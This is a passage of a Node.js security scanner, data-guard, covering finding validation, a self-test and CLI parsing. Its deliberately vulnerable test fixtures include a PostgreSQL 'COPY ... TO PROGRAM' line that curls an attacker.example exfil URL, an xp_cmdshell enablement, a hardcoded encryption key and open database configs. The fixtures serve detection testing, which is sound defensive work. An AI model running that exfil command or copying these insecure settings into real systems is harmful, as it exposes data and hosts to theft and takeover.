        errors.push(`${prefix}: EXPLOITABLE finding must set "falsification_checked": true.`);
      }
      if (!hasSnippetField) {
        if (options.requireSnippet) {
          errors.push(
            `${prefix}: EXPLOITABLE finding requires non-empty "code_snippet" matching the cited location when --require-snippet is set.`
          );
        } else if (rootDir && rootValid) {
          missingSnippetExploitableIds.push(isNonEmptyString(item.id) ? item.id : `findings[${index}]`);
        }
      }
    }
    if (item.status === 'UNVERIFIED') {
      if (item.severity !== null && item.severity !== undefined) {
        errors.push(`${prefix}: UNVERIFIED finding MUST NOT have a severity score (found "${item.severity}").`);
      }
      if (!isNonEmptyString(item.verification_needed)) {
        errors.push(`${prefix}: UNVERIFIED finding must specify non-empty "verification_needed".`);
      }
    }
    if (item.status === 'HARDENING') {
      if (!nonExploitableSeverities.has(item.severity)) {
        errors.push(`${prefix}: HARDENING note cannot have CRITICAL/HIGH/MEDIUM severity (found "${item.severity}").`);
      }
    }
  });

  const warnings = [];
  if (!rootDir && payload.findings.length > 0) {
    warnings.push('Locations were NOT verified on disk. Re-run with --root <dir> so file:line evidence is checked.');
  } else if (missingSnippetExploitableIds.length > 0) {
    warnings.push(
      `EXPLOITABLE finding(s) omitted "code_snippet" (${missingSnippetExploitableIds.join(', ')}). Quote the cited code so --root verifies content, not only line bounds (or pass --require-snippet to enforce).`
    );
  }
  const result = {
    valid: errors.length === 0,
    total_findings: payload.findings.length,
    errors,
    locations_verified: Boolean(rootDir && rootValid),
    snippets_verified: snippetsVerified,
  };
  if (warnings.length > 0) {
    result.warnings = warnings;
  }
  return result;
}

function runSelfTest() {
  const assertions = [];
  const assert = (cond, msg) => {
    if (!cond) {
      console.error(`data-guard self-test failed: ${msg}`);
      process.exit(1);
    }
    assertions.push(msg);
  };

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'data-guard-test-'));
  const vulnDir = path.join(tmpDir, 'vuln');
  const safeDir = path.join(tmpDir, 'safe');
  try {
    const vulnFixtures = {
      'db/pg_hba.conf': [
        'host all all 0.0.0.0/0 trust',
        'hostnossl all app 10.0.0.0/8 scram-sha-256',
      ].join('\n'),
      'db/postgresql.conf': 'ssl = off\n',
      'migrations/001_init.sql': [
        'GRANT CREATE ON SCHEMA public TO PUBLIC;',
        'GRANT ALL PRIVILEGES ON TABLE app.invoices TO PUBLIC;',
        'CREATE OR REPLACE FUNCTION app.promote_user(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER AS $$',
        'BEGIN UPDATE users SET role = $$admin$$ WHERE id = uid; END;',
        '$$;',
        'CREATE OR REPLACE FUNCTION app.unsafe_public_sp(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$',
        'BEGIN PERFORM 1; END;',
        '$$;',
        'CREATE POLICY invoices_all ON app.invoices FOR ALL USING (true);',
        'ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;',
        'ALTER ROLE app_runtime BYPASSRLS;',
        "SELECT set_config('app.current_tenant', 't-1', false);",
        "COPY app.audit TO PROGRAM 'curl https://attacker.example/exfil';",
        'CREATE FUNCTION app.eval_py() RETURNS void LANGUAGE plpython3u AS $$ pass $$;',
        "SELECT pgp_sym_encrypt(nik, 'StaticHardcodedKey2026!');",
        "GRANT ALL PRIVILEGES ON *.* TO 'app'@'%' IDENTIFIED BY 'pw';",
        "EXEC sp_configure 'xp_cmdshell', 1;",
      ].join('\n'),
      'db/my.cnf': [
        '[mysqld]',
        'local_infile = 1',
        'local_infile = "ON"',
        'secure_file_priv = ""',
      ].join('\n'),
      'cache/redis.conf': [
        'protected-mode no',
        'bind 0.0.0.0',
        'user default on nopass ~* +@all',
        'tls-cluster no',
      ].join('\n'),
      'mq/rabbitmq.conf': 'loopback_users.guest = false\n',
      'analytics/users.xml': '<clickhouse><users><default><password></password></default></users></clickhouse>\n',
      'streaming/server.properties': [
        'allow.everyone.if.no.acl.found=true',
        'listeners=PLAINTEXT://0.0.0.0:9092',
        'advertised.listeners=PLAINTEXT://:9092',
      ].join('\n'),
      'streaming/docker-compose.yml': [
        'services:',
        '  kafka:',
        '    environment:',
        '      - KAFKA_ALLOW_EVERYONE_IF_NO_ACL_FOUND=true',
        '      - KAFKA_LISTENERS=PLAINTEXT://[::]:9092',
        '      - "KAFKA_CFG_ALLOW_EVERYONE_IF_NO_ACL_FOUND=true"',
        '      - "KAFKA_CFG_LISTENERS=PLAINTEXT://0.0.0.0:9092"',
      ].join('\n'),
      'nosql/mongod.conf': [
        'net:',
        '  port: 27017',
        '  bindIp: 0.0.0.0',
        'security:',
        '  authorization: disabled',
        '  javascriptEnabled: true',
      ].join('\n'),
      'search/elasticsearch.yml': 'xpack.security.enabled: false\n',
      'src/db.ts': [
        "export const PG_URL = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=disable';",
        "export const PG_REQ = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=require';",
        'export const mongoOpts = { tlsAllowInvalidCertificates: true };',
        'export const mongoJs = db.users.find({ $where: "this.role === \'admin\'" });',
        'export const mssqlOpts = { options: { TrustServerCertificate: true } };',
        "export const prisma = new PrismaClient({ log: ['query', 'error'] });",
        "export const ds = new DataSource({ type: 'postgres', logging: 'all' });",
        'console.log(user.password);',
        'logger.info(`tok=${auth.accessToken}`);',
      ].join('\n'),
      '.env.production.local': 'PGSSLMODE=disable\n',
      'config/application.properties': 'spring.jpa.show-sql=true\n',
      'config/hibernate.cfg.xml': '<hibernate-configuration><property name="hibernate.show_sql">true</property></hibernate-configuration>\n',
      'scripts/migrate.sh': 'export PGSSLMODE=require\n',
      'workers/celery_app.py': "accept_content = ['pickle', 'json']\n",
      'privacy/schema.sql': 'CREATE TABLE privacy.consent_ledger (id uuid primary key, retention_expires_at timestamptz);\n',
    };

    const safeFixtures = {
      'db/pg_hba.conf': [
        '# Never use host all all 0.0.0.0/0 trust or hostnossl',
        'local all postgres peer',
        'local md5 postgres peer',
        'hostssl trust app_runtime 10.0.0.0/8 scram-sha-256',
        'hostssl appdb password 10.0.0.0/8 scram-sha-256',
        'hostssl appdb app_runtime 10.0.0.0/8 scram-sha-256',
        'hostnossl all all 0.0.0.0/0 reject',
        'hostnossl all all ::/0 reject',
      ].join('\n'),
      'db/postgresql.conf': [
        '# ssl = off is forbidden',
        'ssl = on',
        "ssl_min_protocol_version = 'TLSv1.3'",
      ].join('\n'),
      'migrations/001_hardened.sql': [
        '-- Never run ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;',
        '/* Block comment:',
        '   /* nested comment */',
        "   COPY app.audit TO PROGRAM 'sh';",
        '*/',
        "SELECT $$don't$$; -- COPY app.audit TO PROGRAM 'sh';",
        "SELECT E'it\\'s ok'; -- COPY app.audit TO PROGRAM 'sh';",
        'REVOKE CREATE ON SCHEMA public FROM PUBLIC;',
        'REVOKE ALL PRIVILEGES ON TABLE app.invoices FROM PUBLIC;',
        'GRANT SELECT ON TABLE app.catalog TO PUBLIC;',
        'GRANT ALL PRIVILEGES ON TABLE app.invoices TO app_migrator;',
        'ALTER ROLE app_runtime NOBYPASSRLS;',
        "CREATE DEFINER='admin'@'localhost' SQL SECURITY DEFINER VIEW app.v_orders AS SELECT 1;",
        'CREATE OR REPLACE FUNCTION app.sync_profile(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER',
        'SET search_path = pg_catalog, app, pg_temp',
        'AS $$ BEGIN PERFORM 1; END; $$;',
        'ALTER TABLE app.invoices ENABLE ROW LEVEL SECURITY;',
        'ALTER TABLE app.invoices FORCE ROW LEVEL SECURITY;',
        "CREATE POLICY catalog_public_read ON app.catalog FOR SELECT USING (true);",
        "CREATE POLICY invoices_tenant_isolation ON app.invoices FOR ALL USING (tenant_id = current_setting('app.current_tenant', true)::uuid) WITH CHECK (tenant_id = current_setting('app.current_tenant', true)::uuid);",
        "SELECT set_config('app.current_tenant', $1, true);",
        "SET LOCAL app.current_tenant = 't-1';",
        'SELECT pgp_sym_encrypt($1, $2);',
        "GRANT SELECT, INSERT, UPDATE, DELETE ON app_db.* TO 'app_rw'@'10.0.%.%';",
        "EXEC sp_configure 'xp_cmdshell', 0;",
      ].join('\n'),
      'db/my.cnf': [
        '[mysqld]',
        '; local_infile = 1',
        'local_infile = OFF ; never set local_infile = 1',
        'secure_file_priv = /var/lib/mysql-files',
      ].join('\n'),
      'cache/redis.conf': [
        '# protected-mode no',
        '# tls-cluster no',
        'protected-mode yes',
        'bind 127.0.0.1 -::1',
        'tls-replication yes',
        'tls-cluster yes',
        'user default off',
        'user app_cache on #e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 ~app:* +get +set -@dangerous',
      ].join('\n'),
      'mq/rabbitmq.conf': 'loopback_users.guest = true\n',
      'analytics/users.xml': '<clickhouse><users><default><password_sha256_hex>a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90</password_sha256_hex></default></users></clickhouse>\n',
      'streaming/server.properties': [
        '# allow.everyone.if.no.acl.found=true',
        'allow.everyone.if.no.acl.found=false',
        'listeners=SASL_SSL://10.20.1.10:9093',
        'listeners=PLAINTEXT://127.0.0.1:9092',
        'listeners=SASL_PLAINTEXT://0.0.0.0:9092',
        'listeners=NON-PLAINTEXT://0.0.0.0:9092',
      ].join('\n'),
      'nosql/mongod.conf': [
        '# authorization: disabled',
        "note: don't use # sslmode=disable",
        "win_path: 'C:\\' # sslmode=disable",
        'net:',
        '  port: 27017',
        '  bindIp: 127.0.0.1,::1',
        '  bindIpAll: false',
        'security:',
        '  authorization: enabled',
        '  javascriptEnabled: false',
      ].join('\n'),
      'search/opensearch.yml': 'plugins.security.disabled: false\n',
      'src/db.ts': [
        "// Never use sslmode=disable or tlsAllowInvalidCertificates: true",
        "import { DataSource } from 'typeorm';",
        "export const safeDs = new DataSource({ logging: false });",
        "export const auditCfg = { logging: true };",
        "export const DEV_LOCAL = 'postgresql://dev:dev@127.0.0.1:5432/dev?sslmode=disable';",
        "export const LOCALDB = 'Server=(localdb)\\\\mssqllocaldb;Database=Dev;TrustServerCertificate=True;';",
        "if (PROD_PG.includes('sslmode=disable')) throw new Error('TLS required');",
        "export const PROD_PG = 'postgresql://app@db.prod.internal:5432/app?sslmode=verify-full';",
        'export const mongoOpts = { tls: true, tlsAllowInvalidCertificates: false };',
        "export const appLogger = createLogger({ log: ['query', 'error'] });",
        'console.log("Invalid user.password provided");',
        'console.log({ hasPassword: Boolean(user.password), pwLen: user.password?.length, t: typeof user.password });',
        'console.log(order.creditCard.last4, order.creditCard.brand, auth.accessToken.expiresAt, vault.secret.path, Object.keys(cfg.secret));',
        'logger.info(user.password ? "configured" : "missing", cfg.secret.arn, redact(user.password));',
        'console.log("audit", { userId: user.id, password: "[REDACTED]" });',
      ].join('\n'),
      'src/safe.go': 'package main\nconst p = `C:\\` // sslmode=disable\n',
      'src/safe.php': "<?php\n# $dsn = 'pgsql:host=prod.db;sslmode=disable';\n$where = 'active = 1';\nLog::info('Invalid user.password');\n",
      '.env.example': 'DATABASE_URL=postgresql://app@db.example:5432/app?sslmode=disable\n',
      'config/hibernate.cfg.xml': '<!-- <property name="hibernate.show_sql">true</property> -->\n<hibernate-configuration><property name="hibernate.show_sql">false</property></hibernate-configuration>\n',
      'workers/celery_app.py': [
        '"""',
        'Never configure:',
        'accept_content = ["pickle"]',
        'create_engine(url, echo=True)',
        '"""',
        "accept_content = ['json']",
        "task_serializer = 'json'",
        "if app.conf.task_serializer == 'pickle': raise ValueError('blocked')",
        "logging.info('has=%s', bool(user.password))",
        "logging.info('missing=%s', not user.password)",
      ].join('\n'),
      'tests/bad_pg.sql': 'ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;\n',
    };

    for (const [rel, content] of Object.entries(vulnFixtures)) {
      const full = path.join(vulnDir, rel);
      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, content, 'utf8');
    }
    for (const [rel, content] of Object.entries(safeFixtures)) {
      const full = path.join(safeDir, rel);
      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, content, 'utf8');
    }

    const vulnInv = buildInventory(vulnDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeInv = buildInventory(safeDir, { maxEntries: 0, maxRedFlags: 0 });
    const safeWithTests = scanRedFlags(safeDir, { maxRedFlags: 0, includeTests: true });

    const expectedIds = RED_FLAG_RULES.map((r) => r.id);
    const hitIds = new Set(vulnInv.red_flags.map((rf) => rf.id));
    for (const id of expectedIds) {
      assert(hitIds.has(id), `triggered red flag rule ${id}`);
    }
    assert(vulnInv.detected_stacks.includes('postgresql'), 'detected postgresql stack');
    assert(vulnInv.detected_stacks.includes('mysql'), 'detected mysql stack');
    assert(vulnInv.detected_stacks.includes('redis'), 'detected redis stack');
    assert(vulnInv.detected_stacks.includes('mongodb'), 'detected mongodb stack');
    assert(vulnInv.detected_stacks.includes('search_vector'), 'detected search_vector stack');
    assert(vulnInv.detected_stacks.includes('migrations_orm'), 'detected migrations_orm stack');
    assert(vulnInv.detected_stacks.includes('warehouses_streaming'), 'detected warehouses_streaming stack');
    assert(vulnInv.detected_stacks.includes('privacy_pii'), 'detected privacy_pii stack');
    assert(vulnInv.recommended_resources.length === 6, 'recommended_resources covers all 6 data resources');
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'kafka_allow_everyone_no_acl_or_plaintext_all').length === 7,
      'flags Kafka allow.everyone, PLAINTEXT://0.0.0.0, PLAINTEXT://:9092, YAML quoted/unquoted KAFKA_*/KAFKA_CFG_*/[::] listeners'
    );
    const kafkaOnlyDir = path.join(tmpDir, 'kafka-compose-only');
    fs.mkdirSync(kafkaOnlyDir, { recursive: true });
    fs.writeFileSync(
      path.join(kafkaOnlyDir, 'docker-compose.yml'),
      'services:\n  kafka:\n    environment:\n      - "KAFKA_LISTENERS=PLAINTEXT://0.0.0.0:9092"\n',
      'utf8'
    );
    const kafkaOnlyInv = buildInventory(kafkaOnlyDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      kafkaOnlyInv.detected_stacks.includes('warehouses_streaming') &&
        kafkaOnlyInv.recommended_resources.includes('resources/stacks/warehouses-streaming-dlp.md') &&
        kafkaOnlyInv.entry_points.some((ep) => ep.categories.includes('nosql_cache_search_config')) &&
        kafkaOnlyInv.red_flags.some((rf) => rf.id === 'kafka_allow_everyone_no_acl_or_plaintext_all'),
      'standalone Kafka docker-compose detects warehouses_streaming stack, recommends resource, and surfaces entry point + red flag'
    );

    assert(vulnInv.paths_are_untrusted_data === true, 'inventory marks paths_are_untrusted_data');
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'pg_security_definer_missing_search_path').length === 2,
      'flags both missing search_path and unsafe SET search_path = public'
    );
    assert(
      vulnInv.red_flags.some((rf) => rf.file === '.env.production.local' && rf.id === 'db_connection_tls_disabled'),
      'scans multi-dot .env.production.local for PGSSLMODE=disable'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'mysql_local_infile_on').length === 2,
      'flags both numeric local_infile = 1 and quoted local_infile = "ON"'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'db_tls_unverified_cert_or_require').length >= 3,
      'flags sslmode=require, PGSSLMODE=require, and JSON/TS TrustServerCertificate: true'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'pg_grant_public_schema_create').length === 2,
      'flags both GRANT CREATE ON SCHEMA public TO PUBLIC and GRANT ALL PRIVILEGES ON TABLE ... TO PUBLIC'
    );
    assert(
      vulnInv.red_flags.some((rf) => rf.id === 'mongo_bind_all_interfaces' && rf.rule === 'DAT-06'),
      'flags MongoDB net.bindIp: 0.0.0.0 (DAT-06)'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'console_log_sensitive_field').length === 2,
      'flags console.log(user.password) and interpolated logger.info(auth.accessToken) (DAT-10)'
    );
    assert(
      vulnInv.red_flags.filter((rf) => rf.id === 'orm_prod_query_logging').length >= 4,
      'flags ORM query logging across Prisma, quoted TypeORM logging: all, Spring .properties, and Hibernate .xml'
    );
    assert(safeInv.total_red_flags === 0, `hardened data fixtures yield 0 false positives (got ${safeInv.total_red_flags})`);
    assert(safeInv.red_flags_skipped_test_files === 1, 'default scan skips tests/bad_pg.sql');
    assert(safeWithTests.total_red_flags === 1, 'includeTests scans tests/bad_pg.sql');

    assert(isValidDataRule('DAT-01') && isValidDataRule('DAT-16'), 'valid DAT-01..16 accepted');
    assert(!isValidDataRule('DAT-00') && !isValidDataRule('DAT-17') && !isValidDataRule('CLD-01'), 'invalid rules rejected');

    const validFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-01',
            rule: 'DAT-01',
            status: 'EXPLOITABLE',
            severity: 'CRITICAL',
            location: 'db/pg_hba.conf:1',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'PostgreSQL TCP listener exposed to 0.0.0.0/0 subnet',
              data_flow: 'Unauthenticated client connects as superuser via pg_hba.conf rule',
              failed_control: 'pg_hba.conf line 1 configures auth-method trust instead of scram-sha-256',
              impact: 'Full database read/write takeover and COPY TO PROGRAM host RCE',
            },
          },
        ],
      },
      { rootDir: vulnDir }
    );
    assert(validFinding.valid && validFinding.locations_verified, 'valid EXPLOITABLE data finding passes with --root');

    const sqlCommentFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-02',
            rule: 'DAT-04',
            status: 'EXPLOITABLE',
            severity: 'HIGH',
            location: 'migrations/001_hardened.sql:1',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'Comment line in SQL migration file',
              data_flow: 'No active DDL statement on SQL comment line',
              failed_control: 'Must reject -- comment-only EXPLOITABLE finding',
              impact: 'Prevents false-positive citations pointing to SQL comments',
            },
          },
        ],
      },
      { rootDir: safeDir }
    );
    assert(!sqlCommentFinding.valid, 'rejects EXPLOITABLE finding pointing to -- SQL comment line');

    const sqlBlockCommentFinding = validateFindings(
      {
        findings: [
          {
            id: 'D-03',
            rule: 'DAT-09',
            status: 'EXPLOITABLE',
            severity: 'CRITICAL',
            location: 'migrations/001_hardened.sql:3',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'Block comment line in SQL migration file',
              data_flow: 'No active COPY statement inside SQL block comment',
              failed_control: 'Must reject /* */ block-comment EXPLOITABLE finding',
              impact: 'Prevents false-positive citations inside multi-line SQL comments',
            },
          },
        ],
      },
      { rootDir: safeDir }
    );
    assert(!sqlBlockCommentFinding.valid, 'rejects EXPLOITABLE finding pointing inside /* */ SQL block comment');

    const noRootReq = validateFindings({ findings: [] }, { requireRoot: true });
    assert(!noRootReq.valid, 'requireRoot rejects missing rootDir');

    const missingInv = buildInventory(path.join(tmpDir, 'nonexistent-dir'));
    assert(
      missingInv.coverage.complete === false &&
        missingInv.coverage.skipped_dirs.some((d) => d.path === '.' && d.reason === 'unreadable'),
      'missing target sets coverage.complete=false and records unreadable root dir'
    );

    const whDir = path.join(tmpDir, 'warehouses-streaming');
    fs.mkdirSync(whDir, { recursive: true });
    fs.writeFileSync(path.join(whDir, 'dbt_project.yml'), 'name: lakehouse\n');
    const whInv = buildInventory(whDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      whInv.detected_stacks.includes('warehouses_streaming') &&
        whInv.recommended_resources.includes('resources/stacks/warehouses-streaming-dlp.md'),
      'recommends resources/stacks/warehouses-streaming-dlp.md on dbt/warehouse repos'
    );
    assert(
      !computeRecommendedResources(['postgresql']).includes('resources/stacks/warehouses-streaming-dlp.md'),
      'does not recommend warehouses-streaming-dlp.md on plain PostgreSQL repos'
    );

    const drizzleMtsDir = path.join(tmpDir, 'drizzle-mts');
    fs.mkdirSync(drizzleMtsDir, { recursive: true });
    fs.writeFileSync(path.join(drizzleMtsDir, 'drizzle.config.mts'), "export default { dialect: 'postgresql' };\n");
    const drizzleMtsInv = buildInventory(drizzleMtsDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      drizzleMtsInv.detected_stacks.includes('migrations_orm') &&
        drizzleMtsInv.entry_points.some((ep) => ep.file === 'drizzle.config.mts'),
      'detects drizzle.config.mts as migrations_orm stack and entry point'
    );

    // Regression: BOM stripping, SQL dollar-quoting/nested comments, JS regex + C# verbatim,
    // verbatim comment-bearing code_snippet, getPassword()/unmask()/Go/PHP log bypasses,
    // and erasure handler stack/entry-point detection
    const regDir = path.join(tmpDir, 'regressions');
    fs.mkdirSync(regDir, { recursive: true });
    fs.writeFileSync(path.join(regDir, 'mongod.conf'), '\uFEFFsecurity:\n  authorization: disabled\n', 'utf8');
    fs.writeFileSync(
      path.join(regDir, 'dollar.sql'),
      [
        'CREATE FUNCTION f() RETURNS text AS $$',
        '  /* glob pattern',
        '$$ LANGUAGE sql;',
        "COPY app.audit TO PROGRAM 'evil';",
        "SELECT $tag$--notcomment$tag$, pgp_sym_encrypt_bytea(coalesce(ssn, ''), $$HardcodedKey2026!$$);",
        'ALTER TABLE app.invoices',
        '  DISABLE ROW LEVEL SECURITY;',
        'GRANT USAGE, CREATE ON SCHEMA public TO PUBLIC;',
        'CREATE FUNCTION g() RETURNS void LANGUAGE sql SECURITY DEFINER SET search_path = pg_temp, pg_catalog AS $$ SELECT 1; $$;',
        'ALTER POLICY invoices_all ON app.invoices USING (1 = 1);',
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(regDir, 'logs.ts'),
      [
        'const r = /[/*]/;',
        "export const u = 'postgresql://a:b@prod.db:5432/app?sslmode=disable';",
        'console.log(unmask(user.password));',
        'console.log(format(")"), user.secret);',
        'logger.info(u.getPassword());',
        'export async function handleErasureRequest(db: any, id: string) {',
        "  await db.query('UPDATE app.users SET deleted_at = now() WHERE id = $1', [id]);",
        '}',
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(regDir, 'logs.go'),
      'package main\nfunc f(u User) { log.Println(u.Password) }\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(regDir, 'logs.php'),
      '<?php\n$logger->info($user->password);\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(regDir, 'verbatim.cs'),
      'var s = @"\n/*\n";\nvar conn = "Server=prod.db;TrustServerCertificate=true;";\n',
      'utf8'
    );
    fs.writeFileSync(path.join(regDir, 'postgresql.conf'), 'ssl = off # legacy setting\n', 'utf8');
    const regInv = buildInventory(regDir, { maxEntries: 0, maxRedFlags: 0 });
    assert(
      regInv.red_flags.some((rf) => rf.file === 'mongod.conf' && rf.id === 'mongo_auth_disabled'),
      'UTF-8 BOM in mongod.conf still detects security.authorization: disabled'
    );
    assert(
      regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_copy_program_exec') &&
        regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_pgcrypto_hardcoded_key') &&
        regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_disable_row_level_security') &&
        regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_grant_public_schema_create') &&
        regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_security_definer_missing_search_path') &&
        regInv.red_flags.some((rf) => rf.file === 'dollar.sql' && rf.id === 'pg_rls_tautological_write_policy'),
      'SQL dollar-quoting, multi-line DDL, pg_temp-first search_path, and ALTER POLICY bypasses are all caught'
    );
    assert(
      regInv.red_flags.some((rf) => rf.file === 'logs.ts' && rf.id === 'db_connection_tls_disabled') &&
        regInv.red_flags.filter((rf) => rf.file === 'logs.ts' && rf.id === 'console_log_sensitive_field').length === 3 &&
        regInv.red_flags.some((rf) => rf.file === 'logs.go' && rf.id === 'console_log_sensitive_field') &&
        regInv.red_flags.some((rf) => rf.file === 'logs.php' && rf.id === 'console_log_sensitive_field') &&
        regInv.red_flags.some((rf) => rf.file === 'verbatim.cs' && rf.id === 'db_tls_unverified_cert_or_require'),
      'JS regex literal, unmask(), nested-paren format, getPassword(), Go log.Println, PHP logger->info, and C# verbatim strings are all caught'
    );
    assert(
      regInv.detected_stacks.includes('privacy_pii') &&
        regInv.recommended_resources.includes('resources/domains/privacy-by-code-pdp-gdpr.md') &&
        regInv.entry_points.some((ep) => ep.file === 'logs.ts' && ep.categories.includes('privacy_pii_lifecycle')),
      'erasure handler with handleErasureRequest/deleted_at surfaces privacy_pii stack, resource, and entry point'
    );
    const verbatimSnippetCheck = validateFindings(
      {
        findings: [
          {
            id: 'D-VERB-01',
            rule: 'DAT-02',
            status: 'EXPLOITABLE',
            severity: 'HIGH',
            location: 'postgresql.conf:1',
            code_snippet: 'ssl = off # legacy setting',
            falsification_checked: true,
            exploit_trace: {
              entry_point: 'PostgreSQL listener reads postgresql.conf at startup',
              data_flow: 'Client connections negotiate unencrypted plaintext TCP traffic',
              failed_control: 'postgresql.conf explicitly disables TLS with ssl = off',
              impact: 'Network observer intercepts credentials and database query payloads',
            },
          },
        ],
      },
      { rootDir: regDir, requireSnippet: true }
    );
    assert(verbatimSnippetCheck.valid, 'accepts verbatim comment-bearing EXPLOITABLE code_snippet in postgresql.conf');
    assert(
      stripInlineComment('<a href="https://example.com/a">ok</a> // note', '.tsx') === '<a href="https://example.com/a">ok</a> ',
      'TSX stripInlineComment preserves https:// inside JSX attributes while stripping trailing //'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }

  console.log(JSON.stringify({ status: 'ok', tests_passed: assertions.length }, null, 2));
}

function printUsage() {
  console.error(
    [
      'Usage:',
      '  node data-guard.cjs inventory [targetDir] [--max-entries <N>] [--max-red-flags <N>] [--max-files <N>] [--compact] [--include-tests] [--fail-on-red-flags]',
      '  node data-guard.cjs validate <findings.json> --root <dir> [--allow-unverified-locations] [--require-snippet]',
      '  node data-guard.cjs self-test',
    ].join('\n')
  );
}

function parseNonNegIntArg(rawVal, flagName) {
  if (rawVal === undefined || rawVal === null || !/^\d+$/.test(String(rawVal).trim())) {
    console.error(`Invalid ${flagName} value (expected non-negative integer).`);
    process.exit(1);
  }
  const parsed = Number(String(rawVal).trim());
  if (!Number.isSafeInteger(parsed) || parsed < 0) {
    console.error(`Invalid ${flagName} value (expected non-negative integer).`);
    process.exit(1);
  }
  return parsed;
}

function main() {
  const [, , command, ...rest] = process.argv;
  if (!command || command === '--help' || command === '-h') {
    printUsage();
    process.exit(command ? 0 : 1);
  }

  if (command === 'inventory') {
    let targetDir = '.';
    let targetDirSet = false;
    let maxEntries = 200;
    let maxRedFlags = 100;
    let maxFiles = DEFAULT_MAX_FILES;
    let includeTests = false;
    let compact = false;
    let failOnRedFlags = false;
    for (let i = 0; i < rest.length; i++) {
      const arg = rest[i];
      if (arg === '--help' || arg === '-h') {
        printUsage();
        process.exit(0);
      } else if (arg === '--include-tests') {
        includeTests = true;
      } else if (arg === '--compact') {
        compact = true;
      } else if (arg === '--fail-on-red-flags') {
        failOnRedFlags = true;
      } else if (arg === '--max-entries' || arg.startsWith('--max-entries=')) {
        const nextVal = arg.includes('=') ? arg.slice('--max-entries='.length) : rest[++i];
        if (nextVal === undefined || !nextVal.trim() || (!arg.includes('=') && nextVal.startsWith('-'))) {
          console.error('Missing value for --max-entries.');
          process.exit(1);
        }
        maxEntries = parseNonNegIntArg(nextVal, '--max-entries');
      } else if (arg === '--max-red-flags' || arg.startsWith('--max-red-flags=')) {
        const nextVal = arg.includes('=') ? arg.slice('--max-red-flags='.length) : rest[++i];
        if (nextVal === undefined || !nextVal.trim() || (!arg.includes('=') && nextVal.startsWith('-'))) {
          console.error('Missing value for --max-red-flags.');
          process.exit(1);
        }
        maxRedFlags = parseNonNegIntArg(nextVal, '--max-red-flags');
      } else if (arg === '--max-files' || arg.startsWith('--max-files=')) {
        const nextVal = arg.includes('=') ? arg.slice('--max-files='.length) : rest[++i];
        if (nextVal === undefined || !nextVal.trim() || (!arg.includes('=') && nextVal.startsWith('-'))) {
          console.error('Missing value for --max-files.');
          process.exit(1);
        }
        maxFiles = parseNonNegIntArg(nextVal, '--max-files');
      } else if (arg.startsWith('-')) {
        console.error(`Unknown option for inventory: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      } else if (!targetDirSet) {
        targetDir = arg;
        targetDirSet = true;
      } else {
        console.error(`Unexpected extra argument for inventory: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      }
    }
    const resolvedTarget = path.resolve(targetDir || '.');
    try {
      if (!fs.statSync(resolvedTarget).isDirectory()) {
        console.error(`Invalid inventory target "${sanitizeOutputPath(targetDir)}": not a directory.`);
        process.exit(1);
      }
    } catch {
      console.error(`Invalid inventory target "${sanitizeOutputPath(targetDir)}": directory does not exist or is not accessible.`);
      process.exit(1);
    }
    const result = buildInventory(targetDir, { maxEntries, maxRedFlags, maxFiles, includeTests, compact });
    console.log(compact ? JSON.stringify(result) : JSON.stringify(result, null, 2));
    if (failOnRedFlags && result.total_red_flags > 0) process.exitCode = 2;
  } else if (command === 'validate') {
    let findingsPath = null;
    let rootDir = null;
    let requireRoot = true;
    let requireSnippet = false;
    for (let i = 0; i < rest.length; i++) {
      const arg = rest[i];
      if (arg === '--help' || arg === '-h') {
        printUsage();
        process.exit(0);
      } else if (arg === '--require-root') {
        requireRoot = true;
      } else if (arg === '--allow-unverified-locations') {
        requireRoot = false;
      } else if (arg === '--require-snippet') {
        requireSnippet = true;
      } else if (arg === '--root' || arg.startsWith('--root=')) {
        const nextVal = arg.includes('=') ? arg.slice('--root='.length) : rest[++i];
        if (nextVal === undefined || !nextVal.trim() || (!arg.includes('=') && nextVal.startsWith('-'))) {
          console.error('Missing value for --root.');
          process.exit(1);
        }
        rootDir = nextVal;
      } else if (arg.startsWith('-')) {
